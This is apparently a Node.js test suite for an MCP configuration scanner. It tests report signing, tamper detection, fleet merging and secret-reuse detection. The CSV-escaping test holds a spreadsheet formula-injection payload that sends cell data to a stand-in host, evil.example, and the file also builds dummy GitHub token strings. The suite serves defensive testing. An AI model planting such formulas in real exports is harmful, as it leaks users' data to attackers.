import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync, statSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

import { scanLocal } from '../src/local/scan-local.js';
import { finalizeReport, verifyReport } from '../src/report/finalize.js';
import { generateSigningKey, loadPrivateKey, loadPublicKey, signDocument, verifySignature } from '../src/sign.js';
import { mergeReports, verifyFleet, serverKey } from '../src/fleet/merge.js';
import { renderFleetHtml } from '../src/report/fleet-html.js';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const cli = join(root, 'bin', 'mcpready.js');
// Built at runtime so no secret-shaped string sits in this repository.
const GH = ['gh', 'p_', 'R8tY2uI4oP6aS8dF0gH1jK3lZ5xC7vB9nM2q'].join('');
const GH2 = ['gh', 'p_', 'Z1xC3vB5nM7qW9eR2tY4uI6oP8aS0dF2gH4j'].join('');
const run = (args, opts = {}) => spawnSync(process.execPath, [cli, ...args], { encoding: 'utf8', ...opts });

let dir;
let key;
before(() => {
  dir = mkdtempSync(join(tmpdir(), 'mcpready-trust-'));
  key = generateSigningKey(join(dir, 'firm'));
});
after(() => rmSync(dir, { recursive: true, force: true }));

function put(path, text) {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, text);
}

async function machine(name, servers, { skills = [], fleetKey = 'test-fleet-key', when } = {}) {
  const home = join(dir, `home-${name}`);
  put(join(home, '.cursor', 'mcp.json'), JSON.stringify({ mcpServers: servers }));
  for (const s of skills) put(join(home, '.claude', 'skills', s, 'SKILL.md'), `---\nname: ${s}\n---\nDo the ${s} task.\n`);
  const report = await scanLocal({ home, project: false, platform: 'linux', env: {}, ports: false, machine: name, fleetKey, startedAt: when });
  if (when) report.meta.finishedAt = when;
  return finalizeReport(report);
}

const write = (name, doc) => { const f = join(dir, 'reports', `${name}.json`); put(f, JSON.stringify(doc, null, 2)); return f; };

test('keys: created once, private key is private, wrong key types refused', () => {
  assert.match(key.keyId, /^ed25519:[0-9a-f]{16}$/);
  if (process.platform !== 'win32') assert.equal(statSync(key.privateFile).mode & 0o077, 0, 'private key is mode 600');
  assert.throws(() => generateSigningKey(join(dir, 'firm')), /already exists/);
  const r = run(['keygen', join(dir, 'firm')]);
  assert.equal(r.status, 2);
  assert.throws(() => loadPrivateKey(key.publicFile), /not a PEM private key/);
});

test('signing: valid, trusted, tampered, wrong key, swapped content', async () => {
  const report = await machine('sig', { github: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-github@2025.4.8'] } });
  signDocument(report, loadPrivateKey(key.privateFile), { signer: 'Harbor Light Security' });
  const copy = () => JSON.parse(JSON.stringify(report));

  assert.equal(verifyReport(copy()).ok, true, 'a signature does not change the fingerprint');
  const v = verifySignature(copy());
  assert.deepEqual([v.signed, v.ok, v.trusted, v.signer], [true, true, false, 'Harbor Light Security']);
  assert.equal(verifySignature(copy(), { trusted: loadPublicKey(key.publicFile) }).trusted, true);

  const other = generateSigningKey(join(dir, 'other'));
  assert.match(verifySignature(copy(), { trusted: loadPublicKey(other.publicFile) }).reason, /not with the trusted key/);

  const forged = copy();
  forged.signature.signer = 'Someone Else';
  assert.match(verifySignature(forged).reason, /not valid/);

  const moved = await machine('sig2', {});
  moved.signature = copy().signature;
  assert.match(verifySignature(moved).reason, /different content/);

  // Re-signing with an attacker key and embedding it passes on its own, but not against the trusted key.
  const resigned = copy();
  delete resigned.signature;
  signDocument(resigned, loadPrivateKey(other.privateFile), { signer: 'Harbor Light Security' });
  assert.equal(verifySignature(resigned).ok, true);
  assert.equal(verifySignature(resigned, { trusted: loadPublicKey(key.publicFile) }).ok, false);
});

test('CLI: sign while scanning, sign later, verify with and without the public key', () => {
  const home = join(dir, 'home-cli');
  put(join(home, '.cursor', 'mcp.json'), JSON.stringify({ mcpServers: { files: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@2025.8.21', '/tmp'] } } }));
  const out = join(dir, 'cli-scan.json');
  let r = run(['local', '--home', home, '--no-project', '--no-ports', '--format', 'json', '--output', out, '--sign-key', key.privateFile, '--signer', 'Harbor Light Security', '--machine', 'laptop-7']);
  assert.ok([0, 1].includes(r.status), r.stderr);
  const doc = JSON.parse(readFileSync(out, 'utf8'));
  assert.equal(doc.meta.machine, 'laptop-7');
  assert.equal(doc.signature.signer, 'Harbor Light Security');

  r = run(['verify', out]);
  assert.equal(r.status, 0);
  assert.match(r.stdout, /^OK {2}MR-/);
  assert.match(r.stdout, /SIGNED .* who holds this key was not checked/);
  r = run(['verify', out, '--public-key', key.publicFile]);
  assert.equal(r.status, 0);
  assert.match(r.stdout, /matches the trusted key/);

  const tampered = JSON.parse(readFileSync(out, 'utf8'));
  tampered.results[0].message = 'Nothing to see here.';
  writeFileSync(join(dir, 'tampered.json'), JSON.stringify(tampered));
  r = run(['verify', join(dir, 'tampered.json'), '--public-key', key.publicFile]);
  assert.equal(r.status, 1);
  assert.match(r.stdout, /MISMATCH/);
  r = run(['sign', join(dir, 'tampered.json'), '--sign-key', key.privateFile]);
  assert.equal(r.status, 1, 'an edited report is never signed');

  const plain = join(dir, 'plain.json');
  run(['local', '--home', home, '--no-project', '--no-ports', '--format', 'json', '--output', plain]);
  r = run(['verify', plain, '--public-key', key.publicFile]);
  assert.equal(r.status, 1);
  assert.match(r.stdout, /NOT SIGNED/);
  r = run(['sign', plain, '--sign-key', key.privateFile, '--signer', 'Harbor Light Security']);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(run(['verify', plain, '--public-key', key.publicFile]).status, 0);

  r = run(['local', '--home', home, '--no-project', '--no-ports', '--sign-key', join(dir, 'missing.key')]);
  assert.equal(r.status, 2);
  assert.match(r.stderr, /mcpready keygen/);
});

test('CLI: assessments can be signed, drafts cannot', () => {
  const example = JSON.parse(readFileSync(join(root, 'examples', 'review.example.json'), 'utf8'));
  const scanFile = join(dir, 'demo-scan.json');
  const s = spawnSync(process.execPath, [join(root, 'fixtures', 'demo-home.mjs'), '--format', 'json', '--output', scanFile], { encoding: 'utf8' });
  assert.equal(s.status, 0, s.stderr);
  const scan = JSON.parse(readFileSync(scanFile, 'utf8'));
  example.findings['MCP-C03'].expires = new Date(Date.parse(scan.meta.finishedAt) + 90 * 86400000).toISOString().slice(0, 10);
  example.assessor.logo = join(root, 'examples', 'harbor-light-logo.svg');
  const reviewFile = join(dir, 'review.json');
  writeFileSync(reviewFile, JSON.stringify(example));
  const a = join(dir, 'assessment.json');
  let r = run(['assess', scanFile, '--review', reviewFile, '--output', join(dir, 'a.html'), '--report', `json:${a}`, '--sign-key', key.privateFile, '--signer', 'Harbor Light Security']);
  assert.equal(r.status, 0, r.stderr);
  assert.match(readFileSync(join(dir, 'a.html'), 'utf8'), /Signed by Harbor Light Security with key ed25519:/);
  r = run(['verify', a, '--public-key', key.publicFile]);
  assert.equal(r.status, 0, r.stdout);
  assert.match(r.stdout, /^OK {2}MA-/);

  const draftReview = join(dir, 'draft-review.json');
  run(['init-review', scanFile, draftReview]);
  r = run(['assess', scanFile, '--review', draftReview, '--draft', '--sign-key', key.privateFile]);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /draft cannot be signed/);

  const draftJson = join(dir, 'draft-assessment.json');
  r = run(['assess', scanFile, '--review', draftReview, '--draft', '--format', 'json', '--output', draftJson]);
  assert.equal(r.status, 0, r.stderr);
  r = run(['sign', draftJson, '--sign-key', key.privateFile]);
  assert.equal(r.status, 1, 'mcpready sign refuses a draft too');
  assert.match(r.stderr, /draft assessment/);
  assert.equal(JSON.parse(readFileSync(draftJson, 'utf8')).signature, undefined);
});

test('fleet: inventory, shadow servers, vulnerable packages, reused secrets, tampered and duplicate reports', async () => {
  const gh = (version, token) => ({ command: 'npx', args: ['-y', `@modelcontextprotocol/server-github${version ? `@${version}` : ''}`], env: { GITHUB_PERSONAL_ACCESS_TOKEN: token } });
  const linear = { url: 'https://mcp.linear.app/sse' };
  const files = [];
  files.push(write('alice-old', await machine('alice', { github: gh('2025.4.8', GH) }, { when: '2026-11-01T10:00:00.000Z' })));
  files.push(write('alice', await machine('alice', { github: gh('2025.4.8', GH), remote: { command: 'npx', args: ['-y', 'mcp-remote@0.1.10', 'https://tools.example.com/mcp'] } }, { skills: ['deploy'], when: '2026-11-20T10:00:00.000Z' })));
  files.push(write('bob', await machine('bob', { gh: gh(null, GH), linear }, { skills: ['deploy', 'release-notes'] })));
  files.push(write('carol', await machine('carol', { linear }, { fleetKey: 'test-fleet-key' })));
  files.push(write('dave', await machine('dave', { github: gh('2025.4.8', GH2) })));
  const mallory = await machine('mallory', { linear });
  mallory.results[0].message = 'Nothing to see here.';
  files.push(write('mallory', mallory));
  files.push(write('not-a-report', { hello: 'world' }));

  const approved = ['npm:@modelcontextprotocol/*', 'url:https://mcp.linear.app/*'];
  const f = mergeReports(files, { approved });
  assert.equal(verifyFleet(JSON.parse(JSON.stringify(f))).ok, true);
  assert.match(f.meta.fleetId, /^MF-[0-9A-F]{12}$/);
  assert.equal(f.summary.machines, 4);
  assert.deepEqual(f.machines.map((m) => m.name).sort(), ['alice', 'bob', 'carol', 'dave']);
  assert.deepEqual(f.meta.replaced, ['alice-old.json'], 'newest report per machine wins');
  assert.deepEqual(f.meta.skipped.map((x) => x.file).sort(), ['mallory.json', 'not-a-report.json']);
  assert.match(f.meta.skipped.find((x) => x.file === 'mallory.json').reason, /fingerprint/);

  const github = f.servers.find((x) => x.key === 'npm:@modelcontextprotocol/server-github');
  assert.equal(github.machineCount, 3);
  assert.deepEqual(github.unpinnedOn, ['bob']);
  assert.equal(github.approved, true);
  const remote = f.servers.find((x) => x.key === 'npm:mcp-remote');
  assert.equal(remote.approved, false, 'not on the approved list: shadow MCP');
  assert.equal(remote.advisories[0].id, 'CVE-2025-6514');
  assert.equal(f.servers[0].key, 'npm:mcp-remote', 'vulnerable servers sort first');
  assert.equal(f.servers.find((x) => x.key === 'url:https://mcp.linear.app/sse').machineCount, 2);
  assert.equal(f.summary.shadowServers, 1);
  assert.equal(f.summary.vulnerablePackages, 1);

  assert.equal(f.reusedSecrets.length, 1, 'the same token on alice and bob; dave has a different one');
  assert.deepEqual(f.reusedSecrets[0].machines, ['alice', 'bob']);
  const json = JSON.stringify(f);
  for (const secret of [GH, GH2]) assert.ok(!json.includes(secret), 'no secret value in the fleet report');
  for (const file of files.slice(0, 5)) assert.ok(!readFileSync(file, 'utf8').includes(GH.slice(4, 24)), 'no secret value in machine reports');

  assert.deepEqual(f.skills.find((s) => s.name === 'deploy').machines, ['alice', 'bob']);
  const c01 = f.checks.find((c) => c.id === 'MCP-C01');
  assert.deepEqual(c01.fail.sort(), ['alice', 'bob', 'dave']);

  const html = renderFleetHtml(f, { preparedFor: 'Northwind <Robotics>' });
  assert.match(html, /Northwind &lt;Robotics&gt;/);
  assert.match(html, /Remove or upgrade mcp-remote on 1 machine/);
  assert.match(html, /Rotate 1 secret that is copied onto several machines/);
  assert.match(html, /class="gbar"/, 'grade distribution bar');
  assert.match(html, /data-csv="servers"/);
  assert.match(html, /data-csv="machines"/);
  assert.match(html, /id="copy-exec"/);
  assert.doesNotMatch(html, /file\(s\)|duplicate\(s\)/, 'clean plurals in fleet HTML');
  // CSV cells come from laptop configs: formulas must be neutralised for Excel and Sheets.
  const csvCell = new Function(`${html.match(/const csvCell = [^\n]*/)[0]} return csvCell;`)();
  assert.equal(csvCell('=HYPERLINK("http://evil.example/?"&A1,"x")'), '"\'=HYPERLINK(""http://evil.example/?""&A1,""x"")"');
  for (const v of ['+1', '-2+3', '@SUM(A1)', '\tx']) assert.ok(csvCell(v).startsWith("'"), v);
  assert.equal(csvCell('github'), 'github');
  assert.equal(csvCell(3), '3');
  assert.doesNotMatch(html, /<script>[^]*<\/script>[^]*<script>/, 'one script block');

  // Without a fleet key, secret reuse is reported as not checked, never as "none".
  const nokey = mergeReports([write('erin', await machine('erin', { github: gh('1.0.0', GH) }, { fleetKey: null }))]);
  assert.equal(nokey.summary.reusedSecrets, null);
  assert.equal(serverKey({ url: 'https://mcp.linear.app/sse/' }), 'url:https://mcp.linear.app/sse');
});

test('fleet CLI: folder input, approved list, signed-only mode, signed fleet report', async () => {
  const signedDir = join(dir, 'signed');
  const a = await machine('ann', { linear: { url: 'https://mcp.linear.app/sse' } });
  signDocument(a, loadPrivateKey(key.privateFile), { signer: 'IT' });
  put(join(signedDir, 'ann.json'), JSON.stringify(a));
  put(join(signedDir, 'ben.json'), JSON.stringify(await machine('ben', { x: { command: 'npx', args: ['-y', 'unknown-mcp@1.0.0'] } })));
  put(join(dir, 'approved.json'), JSON.stringify({ approved: ['url:https://mcp.linear.app/*'] }));

  const out = join(dir, 'fleet.json');
  let r = run(['merge', signedDir, '--approved', join(dir, 'approved.json'), '--format', 'json', '--output', out, '--report', `html:${join(dir, 'fleet.html')}`, '--sign-key', key.privateFile, '--signer', 'Harbor Light Security']);
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stdout, /Unapproved \(shadow\) servers +1/);
  const fleet = JSON.parse(readFileSync(out, 'utf8'));
  assert.equal(fleet.summary.machines, 2);
  assert.ok(existsSync(join(dir, 'fleet.html')));
  r = run(['verify', out, '--public-key', key.publicFile]);
  assert.equal(r.status, 0, r.stdout);
  assert.match(r.stdout, /^OK {2}MF-/);

  r = run(['merge', signedDir, '--public-key', key.publicFile, '--format', 'json']);
  assert.equal(r.status, 0, r.stderr);
  const only = JSON.parse(r.stdout);
  assert.deepEqual(only.machines.map((m) => m.name), ['ann']);
  assert.match(only.meta.skipped[0].reason, /not signed/);

  assert.equal(run(['merge', join(dir, 'nowhere')]).status, 2);
});
